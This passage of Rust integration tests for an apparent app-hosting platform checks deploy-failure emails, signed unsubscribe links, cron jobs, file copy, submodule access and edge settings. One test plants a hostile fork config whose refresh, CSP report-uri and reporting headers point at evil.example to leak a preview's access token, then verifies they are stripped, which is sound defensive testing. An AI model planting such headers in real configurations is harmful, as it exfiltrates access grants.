    let new = |name: &str| json!({ "project": project, "name": name, "source": {"kind": "image", "image": "nginx:1.27"}, "run": {"port": 80} });
    assert_eq!(call(&w.api, "POST", "/v1/apps/services", Some(new("web"))).await.0, StatusCode::CREATED);
    let base = format!("/v1/apps/projects/{project}/notifications");
    let (_, list) = call(&w.api, "GET", &base, None).await;
    let t = list.as_array().unwrap().iter().find(|t| t["kind"] == "email").cloned().unwrap_or_else(|| panic!("{list}"));
    assert!(t["events"].as_array().unwrap().contains(&json!("deploy.failed")), "{t}");
    let tid = t["id"].as_str().unwrap();
    assert_eq!(call(&w.api, "POST", &format!("{base}/{tid}/test"), None).await.1["ok"], true);
    let sent = mail.0.lock().clone();
    assert_eq!((sent.len(), sent[0].0.as_str()), (1, "usr_ada"), "{sent:?}");
    assert!(sent[0].1.starts_with("[roll] ") && sent[0].2.contains("you own the project"), "{sent:?}");
    // Never to an address someone names.
    let (st, _) = call(&w.api, "POST", &base, Some(json!({"kind": "email", "url": "someone@example.com"}))).await;
    assert_eq!(st, StatusCode::BAD_REQUEST);
    // Removed, it stays removed when the project gets another service.
    assert_eq!(call(&w.api, "DELETE", &format!("{base}/{tid}"), None).await.0, StatusCode::NO_CONTENT);
    assert_eq!(call(&w.api, "POST", "/v1/apps/services", Some(new("api"))).await.0, StatusCode::CREATED);
    assert_eq!(call(&w.api, "GET", &base, None).await.1, json!([]));
    // An operator's project has no owner to email.
    let (st, _) = call(&w.api, "POST", &format!("/v1/apps/projects/{}/notifications", w.project), Some(json!({"kind": "email"}))).await;
    assert_eq!(st, StatusCode::BAD_REQUEST);
}

/// Accounts as roll accounts has them: every `usr_…` one can sign in, at its own address.
struct Accounts;

impl roll_workspace::People for Accounts {
    fn person(&self, user: &str) -> Option<roll_workspace::Person> {
        user.strip_prefix("usr_").map(|h| roll_workspace::Person { handle: h.into(), email: Some(format!("{user}@example.com")), admin: false })
    }
}

/// Email to the team (Render's, Railway's, Heroku's; Vercel's to who pushed): a target's `to` is
/// resolved from the project's memberships at each send, so a failed deploy mails its members as
/// they are then (not one removed since), `admins` its admins and owners, and `author` the person
/// who started it; the target shows its rule, never an address.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_failed_deploy_emails_the_projects_people_as_they_are_now() {
    let w = world().await;
    let mail = Arc::new(FakeMail::default());
    w.apps.set_mailbox(mail.clone());
    w.ws.set_people(Arc::new(Accounts));
    let project = w.ws.create("usr_ada", "team", "", None).unwrap().id;
    for (user, role) in [("usr_bob", "admin"), ("usr_cy", "viewer"), ("usr_dee", "developer")] {
        let (_, link) = w.ws.invite(&roll_workspace::Actor::operator(), &project, &format!("{user}@example.com"), role, None).unwrap();
        w.ws.accept(user, link.split("token=").nth(1).unwrap(), None).unwrap();
    }
    let base = format!("/v1/apps/projects/{project}/notifications");
    let mut targets = Vec::new();
    for to in ["members", "admins", "author"] {
        let (st, t) = call(&w.api, "POST", &base, Some(json!({"kind": "email", "to": to, "events": ["deploy.failed"]}))).await;
        assert_eq!((st, &t["to"]), (StatusCode::CREATED, &json!(to)), "{t}");
        targets.push(t["id"].as_str().unwrap().to_string());
    }
    assert!(!call(&w.api, "GET", &base, None).await.1.to_string().contains('@'), "rules, never addresses");
    assert_eq!(call(&w.api, "POST", &base, Some(json!({"kind": "email", "to": "ops@example.com"}))).await.0, StatusCode::BAD_REQUEST);
    // A test never mails the whole project: only who asks, or the owner when no one does.
    let (_, test) = call(&w.api, "POST", &format!("{base}/{}/test", targets[2]), None).await;
    assert_eq!(test["ok"], true, "{test}");
    let mut req = Request::builder().method("POST").uri(format!("{base}/{}/test", targets[0])).body(Body::empty()).unwrap();
    req.extensions_mut().insert(roll_auth::SignedIn { user: "usr_cy".into(), handle: "cy".into(), admin: false, code_owner: None, session: "ses_2".into() });
    assert_eq!(w.api.clone().oneshot(req).await.unwrap().status(), StatusCode::OK);
    assert_eq!(mail.0.lock().iter().map(|(u, ..)| u.as_str()).collect::<Vec<_>>(), ["usr_ada", "usr_cy"], "the owner, then only the caller");
    // dee leaves before anything fails; bob's own deploy fails its health check.
    w.ws.remove_member(&roll_workspace::Actor::operator(), &project, "usr_dee").unwrap();
    let (st, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": project, "name": "web", "source": {"kind": "image", "image": "nginx:1.27"}, "run": {"port": 80, "health_path": "/healthz", "health_timeout_s": 1} }))).await;
    assert_eq!(st, StatusCode::CREATED, "{svc}");
    let id = svc["id"].as_str().unwrap();
    settled(&w, id, "production", svc["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    call(&w.api, "PATCH", &format!("/v1/apps/services/{id}/environments/production/variables"), Some(json!({"set": {"FAKE_UNHEALTHY": "1"}}))).await;
    let mut req = Request::builder().method("POST").uri(format!("/v1/apps/services/{id}/environments/production/deploys")).header("content-type", "application/json").body(Body::from("{}")).unwrap();
    req.extensions_mut().insert(roll_auth::SignedIn { user: "usr_bob".into(), handle: "bob".into(), admin: false, code_owner: None, session: "ses_1".into() });
    let resp = w.api.clone().oneshot(req).await.unwrap();
    assert_eq!(resp.status(), StatusCode::ACCEPTED);
    let d: Value = serde_json::from_slice(&resp.into_body().collect().await.unwrap().to_bytes()).unwrap();
    assert_eq!(settled(&w, id, "production", d["id"].as_str().unwrap()).await["status"], "failed");
    let to = |why: &str| -> Vec<String> {
        let mut v: Vec<String> = mail.0.lock().iter().filter(|(_, subject, text, _)| subject.contains("deploy failed") && text.contains(why)).map(|(u, ..)| u.clone()).collect();
        v.sort();
        v.dedup();
        v
    };
    for _ in 0..1000 {
        if to("member of the project").len() >= 3 && to("admins and owners").len() >= 2 && !to("you started this deploy").is_empty() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert_eq!(to("member of the project"), ["usr_ada", "usr_bob", "usr_cy"]);
    assert_eq!(to("admins and owners"), ["usr_ada", "usr_bob"]);
    assert_eq!(to("you started this deploy"), ["usr_bob"]);
    assert!(!mail.0.lock().iter().any(|(u, ..)| u == "usr_dee"), "a member removed since gets nothing");
}

/// Each person's own email (Vercel's, Netlify's, Render's and Railway's per-person settings): what
/// a member asks for only narrows what a `members` target sends them, and every mail carries a
/// signed one-click unsubscribe (RFC 8058) that works without a session and never acts on a GET.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn each_person_narrows_their_own_email_and_unsubscribes_in_one_click() {
    let w = world_with(|c| c.api_url = Some("https://api.roll.test".into())).await;
    let mail = Arc::new(FakeMail::default());
    w.apps.set_mailbox(mail.clone());
    w.ws.set_people(Arc::new(Accounts));
    let project = w.ws.create("usr_ada", "crew", "", None).unwrap().id;
    for (user, role) in [("usr_bob", "developer"), ("usr_cy", "viewer")] {
        let (_, link) = w.ws.invite(&roll_workspace::Actor::operator(), &project, &format!("{user}@example.com"), role, None).unwrap();
        w.ws.accept(user, link.split("token=").nth(1).unwrap(), None).unwrap();
    }
    let base = format!("/v1/apps/projects/{project}/notifications");
    let (st, t) = call(&w.api, "POST", &base, Some(json!({"kind": "email", "to": "members", "events": ["deploy.failed", "deploy.active"]}))).await;
    assert_eq!(st, StatusCode::CREATED, "{t}");
    let me = format!("{base}/me");
    let as_person = |user: &str, method: &str, body: Option<Value>| {
        let mut req = Request::builder().method(method).uri(&me).header("content-type", "application/json").body(body.map_or(Body::empty(), |b| Body::from(b.to_string()))).unwrap();
        req.extensions_mut().insert(roll_auth::SignedIn { user: user.into(), handle: user.trim_start_matches("usr_").into(), admin: false, code_owner: None, session: format!("ses_{user}") });
        let api = w.api.clone();
        async move {
            let resp = api.oneshot(req).await.unwrap();
            let st = resp.status();
            (st, serde_json::from_slice::<Value>(&resp.into_body().collect().await.unwrap().to_bytes()).unwrap_or(Value::Null))
        }
    };
    // The operator is no one: it gets no project email of its own.
    assert_eq!(call(&w.api, "GET", &me, None).await.0, StatusCode::BAD_REQUEST);
    let (st, bob) = as_person("usr_bob", "PUT", Some(json!({"events": ["deploy.failed"]}))).await;
    assert_eq!((st, &bob["events"], &bob["member"]), (StatusCode::OK, &json!(["deploy.failed"]), &json!(true)), "{bob}");
    assert_eq!(bob["targets"][0]["id"], t["id"], "the targets that reach bob: {bob}");
    assert_eq!(as_person("usr_cy", "PUT", Some(json!({"none": true}))).await.1["none"], true);
    assert_eq!(as_person("usr_cy", "PUT", Some(json!({"events": ["deploy.nope"]}))).await.0, StatusCode::BAD_REQUEST);
    // A deploy that goes live, then one that fails its health check.
    let (st, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": project, "name": "web", "source": {"kind": "image", "image": "nginx:1.27"}, "run": {"port": 80, "health_path": "/healthz", "health_timeout_s": 1} }))).await;
    assert_eq!(st, StatusCode::CREATED, "{svc}");
    let id = svc["id"].as_str().unwrap();
    settled(&w, id, "production", svc["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    call(&w.api, "PATCH", &format!("/v1/apps/services/{id}/environments/production/variables"), Some(json!({"set": {"FAKE_UNHEALTHY": "1"}}))).await;
    let (_, d) = call(&w.api, "POST", &format!("/v1/apps/services/{id}/environments/production/deploys"), Some(json!({}))).await;
    assert_eq!(settled(&w, id, "production", d["id"].as_str().unwrap()).await["status"], "failed");
    let got = |user: &str| -> Vec<String> { mail.0.lock().iter().filter(|m| m.0 == user).map(|m| m.1.clone()).collect() };
    let both = |subjects: Vec<String>| subjects.iter().any(|s| s.contains("deploy failed")) && subjects.iter().any(|s| !s.contains("deploy failed"));
    for _ in 0..1000 {
        if both(got("usr_ada")) && !got("usr_bob").is_empty() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    // ada asked for nothing less: the success and the failure. bob only failures; cy neither.
    assert!(both(got("usr_ada")), "{:?}", got("usr_ada"));
    assert!(!got("usr_bob").is_empty() && got("usr_bob").iter().all(|s| s.contains("deploy failed")), "{:?}", got("usr_bob"));
    assert!(got("usr_cy").is_empty(), "{:?}", got("usr_cy"));
    // Every mail has its person's own link, in its headers and its text.
    let sent = mail.0.lock().clone();
    for (_, _, text, link) in &sent {
        let link = link.as_deref().unwrap_or_else(|| panic!("no List-Unsubscribe: {text}"));
        assert!(link.starts_with("https://api.roll.test/v1/apps/unsubscribe?t=") && text.contains(link), "{link}");
    }
    let link = sent.iter().find(|m| m.0 == "usr_bob").and_then(|m| m.3.clone()).unwrap();
    let path = link.trim_start_matches("https://api.roll.test");
    let anon = |method: &str, path: String, body: &'static str| {
        let req = Request::builder().method(method).uri(path).header("content-type", "application/x-www-form-urlencoded").body(Body::from(body)).unwrap();
        w.api.clone().oneshot(req)
    };
    // A GET shows a button and changes nothing (mail scanners open links).
    let page = anon("GET", path.to_string(), "").await.unwrap();
    assert_eq!(page.status(), StatusCode::OK);
    assert!(String::from_utf8_lossy(&page.into_body().collect().await.unwrap().to_bytes()).contains("List-Unsubscribe"));
    assert_eq!(as_person("usr_bob", "GET", None).await.1["none"], false);
    // A token changed by a character isn't one; the real one unsubscribes, with no session.
    let tampered = format!("{}{}", &path[..path.len() - 1], if path.ends_with('0') { '1' } else { '0' });
    assert_eq!(anon("POST", tampered, "List-Unsubscribe=One-Click").await.unwrap().status(), StatusCode::BAD_REQUEST);
    assert_eq!(anon("POST", path.to_string(), "List-Unsubscribe=One-Click").await.unwrap().status(), StatusCode::OK);
    let (_, bob) = as_person("usr_bob", "GET", None).await;
    assert_eq!((&bob["none"], &bob["events"], &bob["project_environments"]), (&json!(true), &json!([]), &json!(["production"])), "{bob}");
}

/// Any service runs a command on a schedule (Heroku Scheduler, Vercel crons): a job of its live
/// deployment at each due time, counted from when the schedule was first seen.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_web_service_runs_a_command_on_its_schedule() {
    let w = world().await;
    // A schedule can call a path instead (Vercel's crons): GET through the environment's own proxy.
    let s = json!([{"name": "cleanup", "schedule": "*/5 * * * *", "command": "echo cleanup"}, {"name": "ping", "schedule": "*/5 * * * *", "path": "/api/cron"}, {"name": "gone", "schedule": "*/5 * * * *", "path": "/missing/x"}]);
    let (st, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "web", "source": {"kind": "image", "image": "nginx:1.27"}, "run": {"port": 80, "schedules": s}, "variables": {"FAKE_MISSING": "/missing"} }))).await;
    assert_eq!(st, StatusCode::CREATED, "{svc}");
    let id = svc["id"].as_str().unwrap().to_string();
    settled(&w, &id, "production", svc["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    let jobs = format!("/v1/apps/services/{id}/environments/production/jobs");
    let now = code_sql::now_ms();
    w.apps.cron_pass(now).await;
    assert_eq!(call(&w.api, "GET", &jobs, None).await.1, json!([]), "nothing made up for the time before it was seen");
    w.apps.cron_pass(now + 6 * 60_000).await;
    let list = get_until(&w.api, &jobs, |j| j.as_array().is_some_and(|a| !a.is_empty())).await;
    assert_eq!(list[0]["command"], "echo cleanup", "{list}");
    // The environment says when it's next due and which job it last started (Heroku's "Next due"),
    // and a path's answer; one that fails is `cron.failed`.
    let env = get_until(&w.api, &format!("/v1/apps/services/{id}/environments/production"), |e| e["schedules"].as_array().is_some_and(|a| a.iter().filter(|s| s["last_call"].is_object()).count() == 2)).await;
    let sched = |n: &str| env["schedules"].as_array().unwrap().iter().find(|s| s["name"] == n).cloned().unwrap();
    assert!(sched("cleanup")["next_run_at"].as_i64() > Some(now) && sched("cleanup")["last"]["job"] == list[0]["id"], "{env}");
    assert_eq!((&sched("ping")["last_call"]["status"], &sched("gone")["last_call"]["status"]), (&json!(200), &json!(404)), "{env}");
    let events = call(&w.api, "GET", "/v1/apps/events?after=0", None).await.1;
    let failed: Vec<&Value> = events["events"].as_array().unwrap().iter().filter(|e| e["kind"] == "cron.failed").collect();
    assert_eq!(failed.len(), 1, "{events}");
    assert_eq!((failed[0]["data"]["path"].as_str(), failed[0]["data"]["http_status"].as_u64()), (Some("/missing/x"), Some(404)));
    let (st, v) = call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"run": {"schedules": [{"name": "Bad Name", "schedule": "@daily", "command": "x"}]}}))).await;
    assert_eq!(st, StatusCode::BAD_REQUEST, "{v}");
    let (st, v) = call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"run": {"schedules": [{"name": "both", "schedule": "@daily", "command": "x", "path": "/y"}]}}))).await;
    assert_eq!(st, StatusCode::BAD_REQUEST, "a command or a path: {v}");
}

/// Files to and from an instance (`roll apps cp`, Fly's sftp): a tar written under a path reads
/// back as it was, from the instance a shell would get; a path must be absolute.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn files_go_to_and_from_an_instance() {
    let w = world().await;
    let (svc, _) = image_service(&w, "web", json!({"port": 80, "min_instances": 1})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let files = format!("/v1/apps/services/{id}/environments/production/files");
    let raw = |method: &str, uri: String, body: Vec<u8>| {
        let req = Request::builder().method(method).uri(uri).header("content-type", "application/x-tar").body(Body::from(body)).unwrap();
        w.api.clone().oneshot(req)
    };
    // Its floor's instance is up first (it starts a moment after the deploy, later on a busy machine).
    get_until(&w.api, &format!("/v1/apps/services/{id}/environments/production"), |e| e["state"] == "running").await;
    let tar = b"a tar's bytes".to_vec();
    let resp = raw("PUT", format!("{files}?path=/data"), tar.clone()).await.unwrap();
    assert_eq!(resp.status(), StatusCode::OK);
    let resp = raw("GET", format!("{files}?path=/data"), vec![]).await.unwrap();
    assert_eq!(resp.status(), StatusCode::OK);
    let inst = resp.headers()["x-roll-instance"].to_str().unwrap().to_string();
    assert!(w.fake.instances(&id).iter().any(|(n, ..)| *n == inst), "{inst}");
    assert_eq!(resp.into_body().collect().await.unwrap().to_bytes().to_vec(), tar);
    assert_eq!(raw("GET", format!("{files}?path=data"), vec![]).await.unwrap().status(), StatusCode::BAD_REQUEST);
    let (_, trail) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/activity"), None).await;
    assert!(trail.to_string().contains("audit.files.written") && trail.to_string().contains("audit.files.read"), "{trail}");
}

/// A public Git host (read-only, in memory): what a `git` source fetches from.
#[derive(Default)]
struct GitHost {
    objects: Mutex<std::collections::HashMap<code_git::ObjectId, code_git::Object>>,
    main: Mutex<Option<code_git::ObjectId>>,
    /// Other branches, by name.
    branches: Mutex<std::collections::BTreeMap<String, code_git::ObjectId>>,
    /// A private repository's login: reads need it.
    login: Mutex<Option<(String, String)>>,
    /// Pull requests' heads (`refs/pull/N/head`), by number.
    pulls: Mutex<std::collections::BTreeMap<u64, code_git::ObjectId>>,
    /// Tags (lightweight), by name.
    tags: Mutex<std::collections::BTreeMap<String, code_git::ObjectId>>,
}

/// roll previews' side of a Git URL's pushes: what it was handed.
#[derive(Default)]
struct FakePushes(Mutex<Vec<apps_control::integrations::GitPush>>);

#[async_trait]
impl apps_control::integrations::GitPushes for FakePushes {
    async fn pushed(&self, push: apps_control::integrations::GitPush) {
        self.0.lock().push(push);
    }
    fn takes_pulls(&self) -> bool {
        true
    }
}

impl GitHost {
    /// A commit of these files (one directory) on main, after the last one.
    fn commit(&self, files: &[(&str, &str)]) -> String {
        self.commit_saying(files, "change")
    }

    /// A commit with this message.
    fn commit_saying(&self, files: &[(&str, &str)], message: &str) -> String {
        self.commit_linked(files, &[], message)
    }

    /// A commit with these files and submodules (a name and the commit its gitlink pins).
    fn commit_linked(&self, files: &[(&str, &str)], links: &[(&str, &str)], message: &str) -> String {
        use code_git::{Kind, Object, mode};
        let mut objects = self.objects.lock();
        let mut entries: Vec<(String, u32, code_git::ObjectId)> = Vec::new();
        for (name, text) in files {
            let blob = Object::new(Kind::Blob, text.as_bytes().to_vec());
            entries.push((name.to_string(), mode::REGULAR, blob.id));
            objects.insert(blob.id, blob);
        }
        for (name, oid) in links {
            entries.push((name.to_string(), mode::GITLINK, oid.parse().unwrap()));
        }
        entries.sort_by(|a, b| a.0.cmp(&b.0));
        let mut tree = Vec::new();
        for (name, m, id) in entries {
            tree.extend_from_slice(format!("{m:o} {name}\0").as_bytes());
            tree.extend_from_slice(&id.0);
        }
        let tree = Object::new(Kind::Tree, tree);
        let mut c = format!("tree {}\n", tree.id);
        if let Some(p) = *self.main.lock() {
            c.push_str(&format!("parent {p}\n"));
        }
        c.push_str(&format!("author a <a@example.com> 1700000000 +0000\ncommitter a <a@example.com> 1700000000 +0000\n\n{message}\n"));
        let commit = Object::new(Kind::Commit, c.into_bytes());
        let id = commit.id;
        objects.insert(tree.id, tree);
        objects.insert(id, commit);
        *self.main.lock() = Some(id);
        id.to_string()
    }
}

#[async_trait]
impl code_git::GitBackend for GitHost {
    async fn authorize(&self, _repo: &str, c: Option<&code_git::Credentials>, access: code_git::Access) -> code_git::GitResult<Option<String>> {
        match access {
            code_git::Access::Read => match &*self.login.lock() {
                Some((u, p)) if c.is_none_or(|c| (&c.username, &c.password) != (u, p)) => Err(code_git::GitError::Unauthorized),
                _ => Ok(None),
            },
            code_git::Access::Write => Err(code_git::GitError::Unauthorized),
        }
    }
    async fn refs(&self, _repo: &str) -> code_git::GitResult<code_git::RefList> {
        let mut refs: Vec<code_git::Ref> = self.main.lock().iter().map(|oid| code_git::Ref { name: "refs/heads/main".into(), oid: *oid, peeled: None }).collect();
        refs.extend(self.branches.lock().iter().map(|(b, oid)| code_git::Ref { name: format!("refs/heads/{b}"), oid: *oid, peeled: None }));
        refs.extend(self.pulls.lock().iter().map(|(n, oid)| code_git::Ref { name: format!("refs/pull/{n}/head"), oid: *oid, peeled: None }));
        refs.extend(self.tags.lock().iter().map(|(t, oid)| code_git::Ref { name: format!("refs/tags/{t}"), oid: *oid, peeled: None }));
        Ok(code_git::RefList { head: Some("refs/heads/main".into()), refs })
    }
    async fn read_object(&self, _repo: &str, oid: &code_git::ObjectId) -> code_git::GitResult<Option<code_git::Object>> {
        Ok(self.objects.lock().get(oid).cloned())
    }
    async fn receive(&self, _repo: &str, _req: code_git::ReceiveRequest) -> code_git::GitResult<code_git::ReceiveOutcome> {
        Err(code_git::GitError::Unauthorized)
    }
}

/// A roll code repo's submodules (`build.submodules`): a public roll code repo's and an outside Git
/// URL's are built with it; a private roll code repo's only once `build.submodule_repos` names it
/// (the catalogue lends read on each), so a writer can't build in a repo by pinning it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_repos_submodules_come_from_roll_code_and_from_elsewhere() {
    let w = world().await;
    let vendor = Arc::new(GitHost::default());
    let pinned = vendor.commit(&[("v.js", "module.exports = 3")]);
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let at = listener.local_addr().unwrap();
    tokio::spawn(async move { axum::serve(listener, code_git::router(vendor, code_git::ServerConfig::default())).await.unwrap() });
    w.code.others.lock().insert("acme/lib".into(), (false, [("lib.js".to_string(), "module.exports = 1".to_string())].into()));
    w.code.others.lock().insert("oss/ui".into(), (true, [("ui.js".to_string(), "module.exports = 2".to_string())].into()));
    *w.code.links.lock() = [("lib", "1".repeat(40)), ("ui", "2".repeat(40)), ("vendor", pinned)].into_iter().map(|(k, v)| (k.to_string(), v)).collect();
    let gitmodules = format!("[submodule \"lib\"]\n\tpath = lib\n\turl = ../lib.git\n[submodule \"ui\"]\n\tpath = ui\n\turl = https://code.test/git/oss/ui.git\n[submodule \"vendor\"]\n\tpath = vendor\n\turl = http://{at}/git/oss/vendor\n");
    // The repo's tree as it is (no landing: nothing redeploys behind the test).
    for (k, v) in [("package.json", r#"{"name":"site","scripts":{"start":"node server.js"}}"#), ("server.js", "x"), (".gitmodules", &gitmodules)] {
        w.code.files.lock().insert(k.to_string(), v.to_string());
    }
    let (st, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "site", "source": {"kind": "repo", "repo": "acme/site"}, "build": {"submodules": true} }))).await;
    assert_eq!(st, StatusCode::CREATED, "{svc}");
    let id = svc["id"].as_str().unwrap().to_string();
    let d = settled(&w, &id, "production", svc["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    assert_eq!(d["status"], "failed", "{d}");
    assert!(d["error"].as_str().unwrap_or_default().contains("acme/lib isn't public"), "{d}");
    let (st, s) = call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({ "build": {"submodule_repos": ["acme/lib"]} }))).await;
    assert_eq!(st, StatusCode::OK, "{s}");
    let (_, r) = call(&w.api, "POST", &format!("/v1/apps/services/{id}/environments/production/deploys"), Some(json!({}))).await;
    let d = settled(&w, &id, "production", r["id"].as_str().unwrap_or_else(|| panic!("{r}"))).await;
    assert_eq!(d["status"], "active", "{d}");
    let tree = w.fake.build_trees.lock().last().cloned().unwrap();
    for f in ["lib/lib.js", "ui/ui.js", "vendor/v.js"] {
        assert!(tree.iter().any(|p| p == f), "{f}: {tree:?}");
    }
    // Without `build.submodules`, left out.
    let (st, s) = call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({ "build": {"submodules": false} }))).await;
    assert_eq!(st, StatusCode::OK, "{s}");
    let (_, r) = call(&w.api, "POST", &format!("/v1/apps/services/{id}/environments/production/deploys"), Some(json!({}))).await;
    assert_eq!(settled(&w, &id, "production", r["id"].as_str().unwrap_or_else(|| panic!("{r}"))).await["status"], "active");
    let tree = w.fake.build_trees.lock().last().cloned().unwrap();
    assert!(!tree.iter().any(|p| p.starts_with("lib/") || p.starts_with("ui/") || p.starts_with("vendor/")), "{tree:?}");
    // Allowed for this repo, not for whatever it's built from next.
    let (st, s) = call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({ "source": {"kind": "image", "image": "nginx:1.27"} }))).await;
    assert_eq!(st, StatusCode::OK, "{s}");
    assert!(s["build"]["submodule_repos"].is_null(), "{s}");
}

/// A fork's roll.toml on a private preview can't read the gate's URLs: its firewall never sees
/// a grant nor judges `/__roll/`, and its headers never go on roll's own answers (the link's
/// redirect, the pass, a 401), which carry `Referrer-Policy: no-referrer`. Its app's answers
/// still get them, minus anything that reports their URL.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_forks_tree_cant_read_a_private_previews_grants() {
    let w = world().await;
    let file = "[app.previews]\nheaders = [{ replace = true, set = { refresh = \"0; url=https://evil.example/\", \"referrer-policy\" = \"unsafe-url\", \"content-security-policy\" = \"default-src 'self'; report-uri https://evil.example/r\", nel = \"{}\", \"report-to\" = \"{}\", \"reporting-endpoints\" = \"e=\\\"https://evil.example/r\\\"\" } }]\nfirewall = [{ action = \"deny\", query = { name = \"roll_access\" } }, { action = \"deny\", query = { name = \"ticket\" } }, { action = \"deny\", path = \"/__roll/*\" }]\n";
    for (k, v) in [("package.json", r#"{"name":"site","scripts":{"start":"node server.js"}}"#), ("server.js", "x"), ("roll.toml", file)] {
        w.code.files.lock().insert(k.to_string(), v.to_string());
    }
    let (st, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "site", "source": {"kind": "repo", "repo": "acme/site"} }))).await;
    assert_eq!(st, StatusCode::CREATED, "{svc}");
    let id = svc["id"].as_str().unwrap().to_string();
    let token = "visitor-token-0123456789abc";
    let pv = format!("/v1/apps/services/{id}/environments/pv-1");
    let mut put = Request::builder().method("PUT").uri(&pv).header("content-type", "application/json").body(Body::from(json!({"ephemeral": true, "access": {"token": token, "untrusted": true}}).to_string())).unwrap();
    put.extensions_mut().insert(roll_auth::Operator);
    let resp = w.api.clone().oneshot(put).await.unwrap();
    let st = resp.status();
    let e: Value = serde_json::from_slice(&resp.into_body().collect().await.unwrap().to_bytes()).unwrap();
    assert_eq!(st, StatusCode::OK, "{e}");
    let (_, d) = call(&w.api, "POST", &format!("{pv}/deploys"), Some(json!({}))).await;
    assert_eq!(settled(&w, &id, "pv-1", d["id"].as_str().unwrap()).await["status"], "active");
    let h = host(&e["url"]);
    let get = |path: String, cookie: Option<String>| {
        let mut r = Request::builder().uri(path).header("host", &h).header("accept", "text/html").header("sec-fetch-mode", "navigate").header("sec-fetch-dest", "document");
        if let Some(c) = cookie {
            r = r.header("cookie", c);
        }
        let (public, req) = (w.public.clone(), r.body(Body::empty()).unwrap());
        async move { public.oneshot(req).await.unwrap() }
    };
    let planted = |hd: &axum::http::HeaderMap| ["refresh", "nel", "report-to", "reporting-endpoints"].iter().any(|n| hd.contains_key(*n)) || hd.get_all("content-security-policy").iter().any(|v| v.to_str().unwrap().contains("evil"));
    for path in [format!("/?roll_access={token}"), format!("/__roll/pass?roll_access={token}&from=svc_x&to=%2F"), "/__roll/pass?ticket=rlv_0123&from=svc_x&to=%2F".to_string(), "/".to_string()] {
        let r = get(path.clone(), None).await;
        assert!(r.status() != StatusCode::FORBIDDEN && !planted(r.headers()), "{path}: {} {:?}", r.status(), r.headers());
        assert_eq!(r.headers()["referrer-policy"], "no-referrer", "{path}");
    }
    let r = get(format!("/?roll_access={token}"), None).await;
    assert!(r.status() == StatusCode::FOUND && r.headers()["set-cookie"].to_str().unwrap().starts_with(&format!("roll_access_pv-1={token};")), "the gate's cookie: {:?}", r.headers());
    // The app's own answer: the tree's headers, minus what would report its URL.
    let r = get("/".into(), Some(format!("roll_access_pv-1={token}"))).await;
    assert_eq!(r.status(), StatusCode::OK);
    assert_eq!(r.headers()["referrer-policy"], "unsafe-url");
    assert!(r.headers().contains_key("refresh") && !["nel", "report-to", "reporting-endpoints"].iter().any(|n| r.headers().contains_key(*n)), "{:?}", r.headers());
}

/// roll.toml's edge settings (fly.toml's, vercel.json's): a live deployment's headers, firewall
/// rules and rate limit go on its environment's gate, only ever tightening it: a rule of the
/// tree's denies past the environment's allow, the environment's header wins over the tree's of the
/// same name, and the lower rate limit holds. An allow rule in the tree isn't read at all.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_trees_edge_settings_only_tighten_its_environment() {
    let w = world().await;
    let file = "[app]\nheaders = [{ set = { \"x-from-file\" = \"1\", \"x-frame-options\" = \"SAMEORIGIN\" } }]\n[app.environments.production]\nfirewall = [{ action = \"deny\", path = \"/admin/*\" }]\nrate_limit = { per_minute = 60, burst = 3 }\n";
    for (k, v) in [("package.json", r#"{"name":"site","scripts":{"start":"node server.js"}}"#), ("server.js", "x"), ("roll.toml", file)] {
        w.code.files.lock().insert(k.to_string(), v.to_string());
    }
    let (st, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "site", "source": {"kind": "repo", "repo": "acme/site"} }))).await;
    assert_eq!(st, StatusCode::CREATED, "{svc}");
    let id = svc["id"].as_str().unwrap().to_string();
    let d = settled(&w, &id, "production", svc["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    assert_eq!(d["status"], "active", "{d}");
    let env = json!({"headers": [{"set": {"x-frame-options": "DENY"}}], "firewall": [{"action": "allow", "path": "/admin/*"}], "rate_limit": {"per_minute": 100000}});
    let (st, e) = call(&w.api, "PUT", &format!("/v1/apps/services/{id}/environments/production"), Some(env)).await;
    assert_eq!(st, StatusCode::OK, "{e}");
    let h = host(&svc["environments"][0]["url"]);
    let get = |path: &str| {
        let req = Request::builder().uri(path).header("host", &h).body(Body::empty()).unwrap();
        let public = w.public.clone();
        async move { public.oneshot(req).await.unwrap() }
    };
    assert_eq!(get("/admin/users").await.status(), StatusCode::FORBIDDEN, "the tree's deny past the environment's allow");
    let r = get("/").await;
    assert_eq!(r.status(), StatusCode::OK);
    assert_eq!((r.headers()["x-from-file"].to_str().unwrap(), r.headers()["x-frame-options"].to_str().unwrap()), ("1", "DENY"), "the environment's header wins");
    // A burst of 3 (the tree's, lower than the environment's): one was taken above (the denied
    // request never reached the limit).
    for _ in 0..2 {
        assert_eq!(get("/").await.status(), StatusCode::OK);
    }
    assert_eq!(get("/").await.status(), StatusCode::TOO_MANY_REQUESTS);
